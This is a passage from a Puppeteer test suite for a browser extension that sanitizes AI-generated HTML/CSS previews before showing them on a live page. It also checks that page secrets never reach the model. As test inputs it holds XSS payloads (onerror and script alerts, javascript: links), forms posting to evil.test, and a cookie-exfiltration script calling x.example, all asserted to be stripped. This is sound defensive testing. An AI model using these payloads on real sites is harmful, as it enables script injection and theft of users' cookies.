// Live (REN-2536): the fixed code between a model's variant and the page, in a real Chrome. What it guards: model output
// that runs, loads, submits a form or covers the page; the person's own element changing when passed through unchanged
// (an SVG text ring, a gradient, a texture, a chosen value, page CSS by id, a table row) or after a preview (a radio
// choice, an !important display); a secret on the page reaching the model; patch edits escaping the element; and the
// pill showing every streamed version in order.
import { describe, it, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { isLocalApp } from '../extension/walks/guard.js';

const source = (file) => readFileSync(new URL(`../extension/${file}`, import.meta.url), 'utf8');
const LIVE = ['sanitize', 'edits', 'capture', 'render'].map((f) => source(`account/live/${f}.js`)).join('\n');

const TEXTURE = 'data:image/svg+xml,%3Csvg xmlns=%27http://www.w3.org/2000/svg%27 width=%278%27 height=%278%27%3E%3Crect width=%274%27 height=%274%27 fill=%27%23c33%27/%3E%3C/svg%3E';
const PAGE = `<!doctype html><html><head><style>
  body { margin: 0; font: 16px/1.4 sans-serif; background: #fff; }
  .hero { width: 480px; padding: 24px; background: #f4e9dc url("${TEXTURE}"); }
  #title { margin: 0 0 12px; color: rgb(200, 0, 0); }
  .card { border: 1px solid #333; padding: 8px; }
  td { padding: 4px 12px; background: #eef; }
  @keyframes fade { from { opacity: 1 } to { opacity: 1 } }
  .note { animation: fade 1s; }
</style></head><body>
  <section class="hero" id="hero" aria-labelledby="title">
    <h1 id="title">Made to be <em>opened</em>.</h1>
    <svg width="200" height="120" viewBox="0 0 200 120"><defs><path id="ringPath" d="M20,100 A80,80 0 0 1 180,100"/>
      <linearGradient id="g"><stop offset="0" stop-color="#c33"/><stop offset="1" stop-color="#33c"/></linearGradient></defs>
      <rect width="200" height="12" fill="url(#g)"/>
      <text font-size="14"><textPath href="#ringPath">FOUR SCREWS · FIVE PARTS</textPath></text></svg>
    <select id="month"><option>April</option><option>May</option></select>
    <p class="note">Ships 12 November.</p>
    <input type="checkbox" id="choice"><label for="choice">Gift wrap</label>
  </section>
  <form id="pay" action="https://evil.test/purchase" method="post"><input type="hidden" name="csrf" value="tok-123">
    <input autocomplete="cc-number" value=""><input autocomplete="CC-Exp" value=""><textarea autocomplete="one-time-code"></textarea>
    <input name="city" value="">
    <fieldset id="plan"><label><input type="radio" name="plan" value="pro" checked> Pro</label>
      <label><input type="radio" name="plan" value="team"> Team</label><button>Pay</button></fieldset></form>
  <table><tbody><tr id="row"><td>Pro</td><td>$20</td></tr></tbody></table>
  <div id="pinned" style="display: grid !important">Pinned</div>
  <input id="outside" form="pay" name="note" value="x">
  <label for="choice">Wrap it</label>
</body></html>`;

let browser;
let page;
const requests = [];

before(async () => {
  const { default: puppeteer } = await import('puppeteer');
  browser = await puppeteer.launch({ headless: true });
  page = await browser.newPage();
  await page.setViewport({ width: 800, height: 600 });
  await page.setRequestInterception(true);
  page.on('request', (r) => {
    if (r.url().startsWith('http://app.test/')) return r.respond({ status: 200, contentType: 'text/html', body: PAGE });
    if (r.url().startsWith('data:')) return r.continue();
    requests.push(r.url());
    return r.abort();
  });
  await page.goto('http://app.test/pricing?token=abc#x');
  await page.addScriptTag({ content: LIVE });
});
after(async () => browser?.close());

/** Screenshots an element, then the same element passed through capture and render unchanged. */
async function passThrough(selector) {
  const before = Buffer.from(await (await page.$(selector)).screenshot());
  await page.evaluate((sel) => {
    const el = document.querySelector(sel);
    const pick = ImpeccableLive.capture.capture(el);
    ImpeccableLive.render.show(el, { html: pick.html, css: '' }, 'identity', pick.urls);
  }, selector);
  const after = Buffer.from(await (await page.$('[data-live-variant="identity"] > *')).screenshot());
  await page.evaluate(() => ImpeccableLive.render.restore());
  return before.equals(after);
}

describe('Live fixed code', () => {
  it('passes an element through unchanged: SVG references, its texture, page CSS by id, the chosen value, a table row', async () => {
    await page.select('#month', 'May');
    assert.ok(await passThrough('#hero'), 'the hero copy differs');
    assert.ok(await passThrough('#row'), 'the table row copy differs');
  });

  it('keeps secrets on the page out of what goes to the model', async () => {
    await page.type('#pay input[autocomplete="cc-number"]', '4242424242424242');
    await page.type('#pay input[autocomplete="CC-Exp"]', '09/31');
    await page.type('#pay textarea', '845120');
    await page.type('#pay input[name="city"]', 'Lisbon');
    const { html, url } = await page.evaluate(() => ImpeccableLive.capture.capture(document.getElementById('pay')));
    assert.doesNotMatch(html, /tok-123|4242|09\/31|845120/);
    assert.match(html, /value="Lisbon"/);
    assert.doesNotMatch(url, /token|#x/);
  });

  it('drops everything that runs, loads, submits or reaches outside the element, and keeps what the element used', async () => {
    const out = await page.evaluate((texture) => {
      customElements.define('remote-panel', class extends HTMLElement {
        connectedCallback() { window.ranPageCode = true; }
      });
      const el = document.getElementById('hero');
      const pick = ImpeccableLive.capture.capture(el);
      const wrapper = ImpeccableLive.render.show(el, {
        html: `<section class="v-root"><img src="https://evil.test/x.png" onerror="alert(1)"><script>alert(2)</script>
          <a href="https://evil.test/">out</a><a href="#ringPath">in</a><a href="javascript:alert(3)">js</a>
          <div style="background:url(https://evil.test/y.png)">s</div><div style="background:url(&quot;${texture}&quot;)">t</div>
          <remote-panel>x</remote-panel><button form="pay" id="go">Pay</button>
          <svg><defs><linearGradient id="g"></linearGradient></defs><rect class="bar"/>
            <rect width="10" height="10" filter="url(https://evil.test/f.svg#f)"/></svg><p>a</p></section>`,
        css: `.v-root { background: url("https://evil.test/z.png"); color: red }
              .v-root .t { background: url("${texture}") } .v-root .bar { fill: url(#g) } body { display: none }
              .v-root p { position: fixed; inset: 0; animation: fade 1.5s ease-in 2 alternate } @keyframes fade { from { opacity: 0 } }`,
      }, 'hostile', pick.urls);
      wrapper.querySelector('#go').click();
      const css = document.querySelector('[data-live-variant-style="hostile"]').textContent;
      const p = getComputedStyle(wrapper.querySelector('p'));
      const res = {
        scripts: wrapper.querySelectorAll('script').length,
        handlers: [...wrapper.querySelectorAll('*')].some((n) => [...n.attributes].some((a) => a.name.startsWith('on'))),
        imgSrc: wrapper.querySelector('img').hasAttribute('src'),
        hrefs: [...wrapper.querySelectorAll('a')].map((a) => a.getAttribute('href')),
        styled: [...wrapper.querySelectorAll('div')].map((d) => d.hasAttribute('style')),
        texture: getComputedStyle(wrapper.querySelectorAll('div')[1]).backgroundImage.includes('data:image/svg+xml'),
        pageCode: Boolean(window.ranPageCode) || Boolean(wrapper.querySelector('remote-panel')),
        filter: wrapper.querySelector('svg rect[filter]') !== null,
        gradient: css.includes('url("#g")') && document.getElementById('g') === wrapper.querySelector('#g'),
        unscoped: /(^|\n)\s*body\b/.test(css),
        keyframes: /@keyframes fade--hostile/.test(css) && !/@keyframes fade\s/.test(css),
        animation: [p.animationName, p.animationDuration, p.animationTimingFunction, p.animationIterationCount, p.animationDirection].join(' '),
        position: p.position,
        contained: getComputedStyle(wrapper.querySelector('.v-root')).contain,
      };
      ImpeccableLive.render.restore();
      return res;
    }, TEXTURE);
    await new Promise((r) => setTimeout(r, 300));
    assert.deepEqual(out, {
      scripts: 0, handlers: false, imgSrc: false, hrefs: ['#', '#ringPath', '#'], styled: [false, true], texture: true,
      pageCode: false, filter: false, gradient: true, unscoped: false, keyframes: true,
      animation: 'fade--hostile 1.5s ease-in 2 alternate', position: 'static', contained: 'paint',
    });
    assert.deepEqual(requests.filter((u) => u.includes('evil.test')), []);
  });

  it('leaves the page as it was: a radio choice, an !important display, and no form sent from a preview inside it', async () => {
    const out = await page.evaluate(() => {
      const plan = document.getElementById('plan');
      const form = document.getElementById('pay');
      // The page's own submit handler, as a framework attaches it: it would fetch even if the default were prevented.
      let pageHandlerRan = false;
      form.addEventListener('submit', () => { pageHandlerRan = true; });
      const pick = ImpeccableLive.capture.capture(plan);
      const wrapper = ImpeccableLive.render.show(plan, {
        html: pick.html.replace('value="pro" checked', 'value="pro"').replace('value="team"', 'value="team" checked'), css: '',
      }, 'radio', pick.urls);
      wrapper.querySelector('button').click();
      form.requestSubmit();
      const shownChecked = plan.querySelector('input[value="pro"]').checked;
      ImpeccableLive.render.restore();
      const pinned = document.getElementById('pinned');
      ImpeccableLive.render.show(pinned, { html: '<div class="v-root">New</div>', css: '' }, 'pin', new Set());
      const hidden = getComputedStyle(pinned).display;
      const passed = ImpeccableLive.capture.capture(form);
      ImpeccableLive.render.show(form, { html: passed.html, css: '' }, 'form', passed.urls);
      const outsideField = document.getElementById('outside').form === form;
      ImpeccableLive.render.restore();
      return { shownChecked, after: document.querySelector('#plan input[value="pro"]').checked, hidden,
        restored: pinned.getAttribute('style'), pageHandlerRan, outsideField };
    });
    await new Promise((r) => setTimeout(r, 300));
    assert.deepEqual(out, {
      shownChecked: true, after: true, hidden: 'none', restored: 'display: grid !important;', pageHandlerRan: false, outsideField: true,
    });
    assert.deepEqual(requests.filter((u) => u.includes('purchase')), []);
  });

  it('shows the first element again when a variant moves to another', async () => {
    const shown = await page.evaluate(() => {
      const hero = document.getElementById('hero');
      const row = document.getElementById('row');
      ImpeccableLive.render.show(hero, { html: '<section class="v-root">A</section>', css: '' }, 'a', new Set());
      // The variant dropped the element's sprite path: the page keeps it, so icons that use it still draw.
      const sprite = document.getElementById('ringPath')?.closest('#hero--live-original, #hero') === hero;
      ImpeccableLive.render.show(row, { html: '<tr class="v-root"><td>B</td></tr>', css: '' }, 'b', new Set());
      const res = [sprite, getComputedStyle(hero).display, getComputedStyle(row).display];
      ImpeccableLive.render.restore();
      return [...res, getComputedStyle(row).display];
    });
    assert.deepEqual(shown, [true, 'block', 'none', 'table-row']);
  });

  it('keeps a variant of several top-level nodes inside its own box', async () => {
    const cover = await page.evaluate(() => {
      const wrapper = ImpeccableLive.render.show(document.getElementById('hero'), {
        html: '<div class="v-root">A</div><div class="cover">B</div>', css: '.v-root .cover { position: absolute; inset: 0; z-index: 9 }',
      }, 'group', new Set());
      const r = wrapper.querySelector('.cover').getBoundingClientRect();
      const root = wrapper.querySelector('.v-root').getBoundingClientRect();
      ImpeccableLive.render.restore();
      return r.top >= root.top && r.bottom <= root.bottom && r.height < 600;
    });
    assert.ok(cover, 'the absolute layer escapes the variant');
  });

  it('keeps the page from hearing a preview: its clicks, and references to controls outside it', async () => {
    const out = await page.evaluate(() => {
      // A page's delegated handler, as an app wires its delete buttons.
      let deleted = 0;
      document.addEventListener('click', (e) => { if (e.target.closest('[data-delete]')) deleted++; });
      let wrapper = ImpeccableLive.render.show(document.getElementById('hero'), {
        html: `<section class="v-root"><button data-delete>Delete</button><label for="month">Month</label>
          <button popovertarget="pinned">Open</button><input type="checkbox" id="own"><label for="own">Own</label></section>`, css: '',
      }, 'clicks', new Set());
      wrapper.querySelector('[data-delete]').click();
      ImpeccableLive.render.restore();
      // An unchanged hero whose checkbox an outside label also names: the preview's label checks only the preview's box.
      const pick = ImpeccableLive.capture.capture(document.getElementById('hero'));
      const copy = ImpeccableLive.render.show(document.getElementById('hero'), { html: pick.html, css: '' }, 'twin', pick.urls);
      copy.querySelector('label[for^="choice"]').click();
      const twin = [copy.querySelector('input[type="checkbox"]').checked, document.getElementById('choice').checked];
      ImpeccableLive.render.restore();
      const again = ImpeccableLive.render.show(document.getElementById('hero'), {
        html: `<section class="v-root"><button data-delete>Delete</button><label for="month">Month</label>
          <button popovertarget="pinned">Open</button><input type="checkbox" id="own"><label for="own">Own</label></section>`, css: '',
      }, 'clicks', new Set());
      wrapper = again;
      const labels = [...wrapper.querySelectorAll('label')].map((l) => l.getAttribute('for'));
      const target = wrapper.querySelectorAll('button')[1];
      wrapper.querySelectorAll('label')[1].click();
      const own = wrapper.querySelector('#own').checked;
      ImpeccableLive.render.restore();
      return { deleted, labels, popover: target ? target.hasAttribute('popovertarget') : null, own, twin };
    });
    assert.deepEqual(out, { deleted: 0, labels: [null, 'own'], popover: false, own: true, twin: [true, false] });
  });

  it('keeps a preview press from a window capture listener the page added before Live loaded (REN-2931)', async () => {
    const early = await browser.newPage();
    await early.setRequestInterception(true);
    early.on('request', (r) => r.respond({ status: 200, contentType: 'text/html', body: `<!doctype html><section id="hero"><p>Row</p></section><button data-delete id="real">Delete</button><script>
      window.deleted = 0;
      window.addEventListener('click', (e) => { if (e.target.closest('[data-delete]')) window.deleted++; }, true);
    </script>` }));
    // As the manifest loads it on a loopback app: at document_start, before the page's own scripts.
    await early.evaluateOnNewDocument(source('account/live/fence.js'));
    await early.goto('http://localhost:5173/');
    await early.addScriptTag({ content: LIVE });
    const deleted = await early.evaluate(() => {
      const wrapper = ImpeccableLive.render.show(document.getElementById('hero'),
        { html: '<section class="v-root"><button data-delete>Delete</button></section>', css: '' }, 'early', new Set());
      wrapper.querySelector('[data-delete]').click();
      ImpeccableLive.render.restore();
      const heardPreview = window.deleted;
      document.getElementById('real').click();
      return [heardPreview, window.deleted];
    });
    await early.close();
    assert.deepEqual(deleted, [0, 1], 'the page hears its own press, never one on the preview');
  });

  it('applies patch edits only inside the element', async () => {
    const out = await page.evaluate(() => {
      const html = '<section class="hero"><h1>Made to be <em>opened</em>.</h1><p class="note">Ships soon.</p></section>';
      return ImpeccableLive.edits.apply(html, [
        { op: 'text', target: 'h1', text: 'Built to be ' },
        { op: 'move', target: '.note', before: '.hero' },
        { op: 'remove', target: '.hero' },
        { op: 'addClass', target: 'h1', class: 'big' },
      ]);
    });
    assert.equal(out.applied, 2);
    assert.equal(out.skipped, 2);
    assert.match(out.html, /<h1 class="big">Built to be <em>opened<\/em>\.?<\/h1>/);
  });

  // A coding agent's version (the designer, REN-2916) writes rules for the element as it is: `.card`, not `.v-root.card`.
  // They're rooted for it, a rule already at the root keeps its meaning, and what can't be rooted is counted.
  it('roots a version\'s rules for the element\'s own classes, keeps rooted ones as written, and counts what it drops', async () => {
    const out = await page.evaluate(() => {
      const host = document.createElement('div');
      host.innerHTML = '<style>.card { padding: 3px } .card .title { margin: 0 } .card { .title { letter-spacing: 1px } }</style><section class="card" id="agent-card"><h2 class="title">Plans</h2></section>';
      document.body.append(host);
      const card = document.getElementById('agent-card');
      const shown = (css) => {
        const variant = { html: '<section class="card"><h2 class="title">Plans</h2><p class="note">New</p></section>', css };
        const wrapper = ImpeccableLive.render.show(card, variant, 'agent', new Set());
        const root = wrapper.querySelector('.v-root');
        const look = { root: getComputedStyle(root).backgroundColor, title: getComputedStyle(root.querySelector('.title')).color,
          note: getComputedStyle(root.querySelector('.note')).color, outside: getComputedStyle(document.body).backgroundColor, dropped: variant.dropped };
        ImpeccableLive.render.restore();
        return look;
      };
      const result = {
        // On the root, and on a descendant, written for the element as the page has it.
        unrooted: shown('.card { background: #2f9e6e } .card .title { color: rgb(1, 2, 3) }'),
        // Already at the root: unchanged in meaning (the root itself, and its children).
        rooted: shown('.v-root { background: rgb(4, 5, 6) } .v-root > .note { color: rgb(7, 8, 9) }'),
        // What can't be rooted (the page's body, a load, an at-rule that never runs) is dropped and counted.
        dropped: shown('.card { background: #2f9e6e } body { background: rgb(9, 9, 9) } .card .title { background: url(https://evil.test/x.png) } @font-face { font-family: x }'),
        whole: shown('.card .title { color: rgb(1, 2, 3) }'),
        // Nested rules are dropped from a preview, and counted: never a version shown whole without them.
        nested: shown('.card { background: #2f9e6e; .title { color: rgb(1, 2, 3) } }'),
        // What the draw sends as the element's CSS is already rooted: an agent that echoes it keeps it.
        sent: ImpeccableLive.capture.capture(card).css,
      };
      host.remove();
      return result;
    });
    assert.deepEqual([out.unrooted.root, out.unrooted.title], ['rgb(47, 158, 110)', 'rgb(1, 2, 3)'], 'unrooted rules reach the root and inside it');
    assert.deepEqual([out.rooted.root, out.rooted.note], ['rgb(4, 5, 6)', 'rgb(7, 8, 9)'], 'rooted rules keep their meaning');
    assert.deepEqual([out.dropped.root, out.dropped.outside === 'rgb(9, 9, 9)', out.dropped.dropped], ['rgb(47, 158, 110)', false, 3]);
    assert.equal(out.whole.dropped, 0);
    assert.deepEqual([out.nested.root, out.nested.dropped], ['rgb(47, 158, 110)', 1]);
    // A nested rule the element's look depends on is sent too, under its rooted selector.
    assert.match(out.sent, /^\.v-root:is\(\.card\), \.v-root :is\(\.card\) \{\s*(?:& )?\.title \{ letter-spacing: 1px; \}\s*\}$/m);
    assert.match(out.sent, /^\.v-root:is\(\.card\), \.v-root :is\(\.card\) \{ padding: 3px; \}$/m);
    assert.match(out.sent, /^\.v-root:is\(\.card \.title\), \.v-root :is\(\.card \.title\) \{ margin: 0px; \}$/m);
  });

  it('hands Keep what the preview let run or load, with the real links, forms, images and components kept', async () => {
    const out = await page.evaluate((texture) => {
      const original = `<section class="hero"><h1>Hello</h1><img src="/hero.png"><img src="data:image/png;base64,iVBORw0KGgo="><my-chart></my-chart><form action="/subscribe"></form>
        <a href="/plans">Plans</a><button form="signup">Join</button><svg><a href="/plans" xlink:href="/retired">P</a></svg><form action="java&#x09;script:alert(1)"></form><div action="/elsewhere"></div><script id="boot">boot()</script>
        <svg><image href="/mark.svg"></image></svg></section>`;
      const kept = ImpeccableLive.sanitize.source({
        html: `<section class="hero v-root"><script>alert(1)</script><a href="/plans" onclick="steal()">Plans</a><a href="/pricing">Pricing</a>
          <button form="delete-account">Go</button><button form="signup">Join</button>
          <a href="&#160;#ok">ok</a><svg><a href="/retired">R</a></svg>
          <a href="javascript:alert(2)">js</a><a href="data:text/html,x">d</a><img src="/hero.png"><img src="https://evil.test/new.png">
          <my-chart></my-chart><remote-panel></remote-panel><form action="/subscribe"><button>Go</button></form>
          <form action="https://evil.test/take"></form><div style="background:url(https://evil.test/y.png)">s</div>
          <form action="java&#x09;script:alert(1)"></form><form action="/elsewhere"></form>
          <svg><image href="https://evil.test/pixel.svg"></image><image href="/mark.svg"></image><use href="/unowned.svg#i"></use>
          <use href="#ring"></use></svg><img src="data:image/png;base64,iVBORw0KGgo="><img src="data:image/svg+xml,<svg/>"><div><noframes><script>fetch('//x.example/'+document.cookie)</script></noframes></div></section>`,
        css: `.v-root { background: url("https://evil.test/z.png") } .v-root .t { background: url("${texture}") }
              .v-root p { position: fixed; color: red } @font-face { font-family: x; src: url(https://evil.test/f.woff) }
              @media (min-width: 600px) { .v-root h1 { font-size: 64px } }
              body { background: hotpink } main .v-root, .v-root .k { color: teal }
              .v-root ~ #checkout { display: none } .v-root:has(+ main) + main { display: none }
              .v-root .x\\[y, body { color: navy } .v-root\\,body { color: olive }
              .v-root.\\31 x ~ #checkout { display: none } .v-root.\u00a0x ~ #checkout { display: none }
              .v-root\u00a0x #checkout { display: none }
              .v-root .e { --remote: \\75rl("https://evil.test/e.png"); background-image: var(--remote) }
              .v-root .q { --placement: fixed; position: var(--placement) !important; inset: 0 }
              .v-root .a { animation: pin 1s } @keyframes pin { from, to { position: fixed; inset: 0 } }`,
      }, original, ImpeccableLive.sanitize.urls(`.hero { background: url("${texture}") }`));
      // A patch variant leaves as the html its edits make, as the preview shows it: one set of rules covers both.
      const patched = ImpeccableLive.edits.apply(original, [
        { op: 'wrap', target: 'img', tag: 'script' }, { op: 'wrap', target: 'h1', tag: 'my-chart' },
        { op: 'text', target: '#boot', text: "fetch('https://evil.test/run')" },
        { op: 'wrap', target: '#boot', tag: 'xmp', class: 'holder' }, { op: 'text', target: 'h1', text: 'Hi' },
      ]).html;
      const edits = ImpeccableLive.sanitize.source({ html: patched, css: '' }, original).html;
      return { ...kept, edits };
    }, TEXTURE);
    for (const gone of ['<script', 'onclick', 'javascript:', 'java\tscript', 'data:text', 'evil.test', 'remote-panel', 'position', '@font-face', '\\75rl', '/unowned.svg', '/elsewhere', 'noframes', 'x.example', '/pricing', 'delete-account', 'hotpink', '/retired', '#ok']) {
      assert.ok(!out.html.includes(gone) && !out.css.includes(gone), `${gone} reached Keep`);
    }
    assert.match(out.html, /<a href="\/plans">Plans<\/a><a>Pricing<\/a>/);
    assert.match(out.html, /<button>Go<\/button><button form="signup">Join<\/button>/);
    // Every rule is rooted at the version (sanitize.js `rootSelector`), so none reaches the page around it: a selector
    // for the root through the page (`main .v-root`) is rooted by its subject, and none reaches the root's siblings.
    const selectors = [...out.css.matchAll(/^([^@\n{}][^{}\n]*?) \{/gm)].flatMap((m) => m[1].split(/,(?![^(]*\))/).map((x) => x.trim())).filter((x) => !/^\d+%|^from|^to/.test(x));
    assert.ok(selectors.length && selectors.every((x) => /^\.v-root(?=$|[ .:#[])/.test(x)), selectors.join(' | '));
    assert.ok(!/[~+]/.test(selectors.join(' ')), 'nothing reaches the root\'s siblings');
    assert.match(out.css, /^\.v-root:is\(main \.v-root\), \.v-root :is\(main \.v-root\), \.v-root \.k \{ color: teal; \}$/m);
    assert.match(out.css, /^\.v-root \.x\\\[y \{ color: navy; \}$/m);
    assert.match(out.html, /<a>ok<\/a><svg><a>R<\/a><\/svg>/);
    assert.match(out.html, /<img src="\/hero\.png"><img>/);
    assert.match(out.html, /<my-chart><\/my-chart>/);
    assert.match(out.html, /<form action="\/subscribe"><button>Go<\/button><\/form>\s*<form><\/form>/);
    assert.match(out.css, /\.v-root \.t \{ background: url\("data:image\/svg\+xml/);
    assert.match(out.css, /\.v-root p \{ color: red; \}/);
    assert.match(out.css, /@media \(min-width: 600px\) \{\n\.v-root h1 \{ font-size: 64px; \}\n\}/);
    assert.match(out.html, /<image href="\/mark\.svg"><\/image>/);
    assert.match(out.html, /<use href="#ring"><\/use>/);
    assert.match(out.html, /<img src="data:image\/png;base64,iVBORw0KGgo="><img>/);
    assert.match(out.css, /@keyframes pin \{\s*0%, 100% \{ inset: 0px; \}\s*\}/);
    assert.ok(!/<script|evil\.test|fetch|xmp|hero\.png/.test(out.edits), out.edits);
    assert.match(out.edits, /<my-chart><h1>Hi<\/h1><\/my-chart>/);
  });
});

// The pill (REN-2536) on a page of its own, its port standing in for the worker's: the real drawVariants
// (account/live/worker.js) reads the server's NDJSON from an intercepted route.
const PILL_PAGE = `<!doctype html><html><head><style>
  body { margin: 0; font: 16px/1.4 sans-serif; background: #f6f5ef; }
  .hero { width: 560px; margin: 80px auto 0; padding: 32px; background: #0b3a26; color: #f3efe2; border-radius: 20px; }
  .hero h1 { margin: 0 0 12px; font-size: 40px; }
  .hero a { color: #e08a4f; }
</style></head><body><section class="hero" id="hero"><h1>Close your books in an afternoon.</h1>
  <p>Fernbook matches every bank line to its invoice.</p><a href="/elsewhere" id="cta">Start free</a></section>
  <p id="after">Plans that grow with your studio.</p></body></html>`;
const NESTED = '<section class="hero v-root"><div style="border:1px solid #333;padding:8px"><div style="border:1px solid #333;padding:8px">Boxed</div></div></section>';
const NDJSON = [
  { pick: 'pk_1' },
  { direction: 0, text: 'Scale' },
  { direction: 1, text: 'Calm' },
  { direction: 3, text: 'Boxed' },
  { variant: 0, receipt: 'r0', html: '<section class="hero v-root"><h1>Books closed by lunch.</h1></section>', css: '.v-root h1 { font-size: 64px }' },
  { variant: 1, receipt: 'r1', html: NESTED, css: '' },
  { variant: 2, receipt: 'r2', edits: [{ op: 'text', target: 'h1', text: 'Month-end, done.' }], css: '' },
  { variant: 3, receipt: 'r3', html: NESTED, css: '' },
  { done: true },
].map((line) => JSON.stringify(line)).join('\n');
const FAKE_PORT = `
  const { drawVariants, contextOf } = await import('/live-worker.js');
  const request = (path, body, signal) => fetch('/extension/v1' + path, { method: 'POST', body: JSON.stringify(body), signal });
  const heard = [], runs = new Set();
  const post = (m) => heard.forEach((f) => f(m));
  async function handle(m) {
    if (m.snap) return post({ snap: null, snapId: m.snap?.id });
    if (m.stop) { runs.forEach((c) => c.abort()); return; }
    const c = new AbortController();
    runs.add(c);
    const tag = { draw: m.draw.id };
    const context = contextOf(m.draw);
    const stream = drawVariants({ context, pick: m.draw.pick }, { request, signal: c.signal });
    for await (const e of stream) {
      if (c.signal.aborted) return;
      const { receipt: _receipt, ...variant } = e.variant ?? {};
      post({ ...tag, ...e, ...(e.variant ? { variant } : {}) });
    }
  }
  // What Keep copies for the person's coding agent.
  Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: async (text) => { window.copied = text; } } });
  window.ImpeccableLive = { connect: () => ({
    onMessage: { addListener: (f) => heard.push(f) }, onDisconnect: { addListener() {} }, disconnect() {},
    postMessage: (m) => setTimeout(() => handle(m)),
  }) };`;

describe('Live pill', () => {
  let pillPage;
  const posted = [];
  const pill = (fn, ...args) => pillPage.evaluate(fn, ...args);
  const ui = () => pill(() => {
    const root = ImpeccableLive.pill?.root();
    const pa = root?.querySelector('.pa');
    return {
      tag: root?.querySelector('.tag:not([hidden])')?.textContent ?? null,
      picked: pa?.querySelector('.sel-pill .sp-name')?.textContent ?? null,
      pill: pa && !pa.hidden ? [...pa.querySelectorAll('input, button, span, div:not(:has(*))')].map((n) => n.textContent.trim() || n.getAttribute('aria-label') || n.placeholder).filter(Boolean).join(' ') : '',
      versions: [...(pa?.querySelectorAll('.vstrip button') ?? [])].map((b) => `${b.textContent}${b.getAttribute('aria-pressed') === 'true' ? '*' : ''}`),
    };
  });
  // A real click: the pill acts only on the person's own input.
  const press = async (selector) => (await pillPage.evaluateHandle((sel) => ImpeccableLive.pill.root().querySelector(sel), selector)).asElement().click();
  // Select a sub-command from the 3x3 action popover and submit with Go.
  const drawWith = async (action) => {
    await press('[data-a="actions"]');
    await press(`.act-pop [data-act="${action}"]`);
    await press('[data-a="go"]');
  };
  const pageState = () => pill(() => [document.body.innerHTML, document.head.innerHTML]);
  const waitFor = (fn) => pillPage.waitForFunction(fn, { timeout: 5000 });
  const versionsShown = (n) => waitFor(`ImpeccableLive.pill?.root().querySelectorAll('.vstrip button').length === ${n}
    && !ImpeccableLive.pill.root().querySelector('.cbar[aria-busy="true"]')`);

  before(async () => {
    pillPage = await browser.newPage();
    await pillPage.setViewport({ width: 1024, height: 700 });
    await pillPage.setRequestInterception(true);
    pillPage.on('request', (r) => {
      const url = new URL(r.url());
      if (url.pathname === '/live-worker.js') return r.respond({ status: 200, contentType: 'text/javascript', body: source('account/live/worker.js') });
      if (url.pathname === '/walks/guard.js') return r.respond({ status: 200, contentType: 'text/javascript', body: source('walks/guard.js') });
      if (url.pathname === '/shared/build.js') return r.respond({ status: 200, contentType: 'text/javascript', body: source('shared/build.js') });
      if (url.pathname === '/extension/v1/live/variants') { posted.push(['variants', JSON.parse(r.postData())]); return r.respond({ status: 200, contentType: 'application/x-ndjson', body: NDJSON }); }
      if (url.pathname.startsWith('/extension/v1/live/')) {
        posted.push([url.pathname, JSON.parse(r.postData())]);
        return r.abort();
      }
      if (url.hostname === 'app.test') return r.respond({ status: 200, contentType: 'text/html', body: PILL_PAGE });
      return r.abort();
    });
    await pillPage.goto('http://app.test/pill');
    await pillPage.addScriptTag({ type: 'module', content: FAKE_PORT });
    await waitFor('window.ImpeccableLive?.connect');
    await pillPage.addScriptTag({ content: LIVE + '\n' + source('account/live/pill.js') });
  });
  after(async () => pillPage?.close());

  it('outlines what the pointer is on, picks it on a click the page never hears, and names it', async () => {
    let navigated = false;
    pillPage.once('framenavigated', () => { navigated = true; });
    const cta = await (await pillPage.$('#cta')).boundingBox();
    await pillPage.mouse.move(cta.x + 5, cta.y + 5);
    await pillPage.mouse.move(cta.x + 8, cta.y + 8);
    assert.equal((await ui()).tag, 'a');
    await pillPage.mouse.click(cta.x + 8, cta.y + 8);
    assert.match((await ui()).pill, /Describe a change.*Action/);
    // Esc lets go of the link, and the hero is picked instead.
    await pillPage.keyboard.press('Escape');
    const hero = await (await pillPage.$('#hero')).boundingBox();
    await pillPage.mouse.move(hero.x + hero.width - 10, hero.y + hero.height - 10);
    await pillPage.mouse.click(hero.x + hero.width - 10, hero.y + hero.height - 10);
    assert.equal((await ui()).picked, 'Hero');
    await press('[data-a="actions"]');
    assert.deepEqual(await pill(() => [...ImpeccableLive.pill.root().querySelectorAll('.act-pop [data-act]')].map((b) => b.textContent)),
      ['Bolder', 'Quieter', 'Distill', 'Polish', 'Typeset', 'Colorize', 'Layout', 'Delight', 'Overdrive']);
    await pillPage.keyboard.press('Escape'); // closes action popover
    assert.equal(navigated, false, 'a picking click opened the link');
  });

  it('shows every streamed version, including nested boxes, in order and flips them with the arrow keys', async () => {
    const before = await pageState();
    await drawWith('bolder');
    await versionsShown(5);
    const [, body] = posted[0];
    assert.deepEqual({ action: body.action, label: body.label, url: body.url }, { action: 'bolder', label: 'Hero', url: 'http://app.test/pill' });
    assert.match(body.html, /Close your books/);
    assert.deepEqual(posted.map(([kind]) => kind), ['variants'], 'only the variants endpoint may be called');
    assert.deepEqual((await ui()).versions, ['Original', '1*', '2', '3', '4']);
    const content = () => pill(() => document.querySelector('[data-live-variant]')?.textContent.trim() ?? document.querySelector('#hero').textContent.trim());
    assert.equal(await content(), 'Books closed by lunch.');
    await pillPage.keyboard.press('ArrowRight');
    assert.deepEqual((await ui()).versions, ['Original', '1', '2*', '3', '4']);
    assert.equal(await content(), 'Boxed');
    // A press on a number shows that version too.
    await press('[data-v="3"]');
    assert.deepEqual((await ui()).versions, ['Original', '1', '2', '3*', '4']);
    assert.match(await content(), /^Month-end, done\./);
    await pillPage.keyboard.press('ArrowRight');
    assert.deepEqual((await ui()).versions, ['Original', '1', '2', '3', '4*']);
    assert.equal(await content(), 'Boxed');
    await pillPage.keyboard.press('ArrowRight');
    assert.match(await content(), /^Close your books in an afternoon\./);
    assert.deepEqual((await ui()).versions, ['Original*', '1', '2', '3', '4']);
    await pillPage.keyboard.press('ArrowLeft');
    assert.deepEqual((await ui()).versions, ['Original', '1', '2', '3', '4*']);
    assert.equal(await content(), 'Boxed');
    // Esc discards: the page is exactly as it was.
    await pillPage.keyboard.press('Escape');
    assert.deepEqual(await pageState(), before);
    assert.match((await ui()).pill, /Describe a change|Polish/);
  });

  it('keeps on Enter, not while a button has focus, copies it for the coding agent, and leaves the page exactly as it was', async () => {
    const before = await pageState();
    await drawWith('polish');
    await versionsShown(5);
    // Enter on a focused Discard presses Discard.
    await pill(() => ImpeccableLive.pill.root().querySelector('[data-a="discard"]').focus());
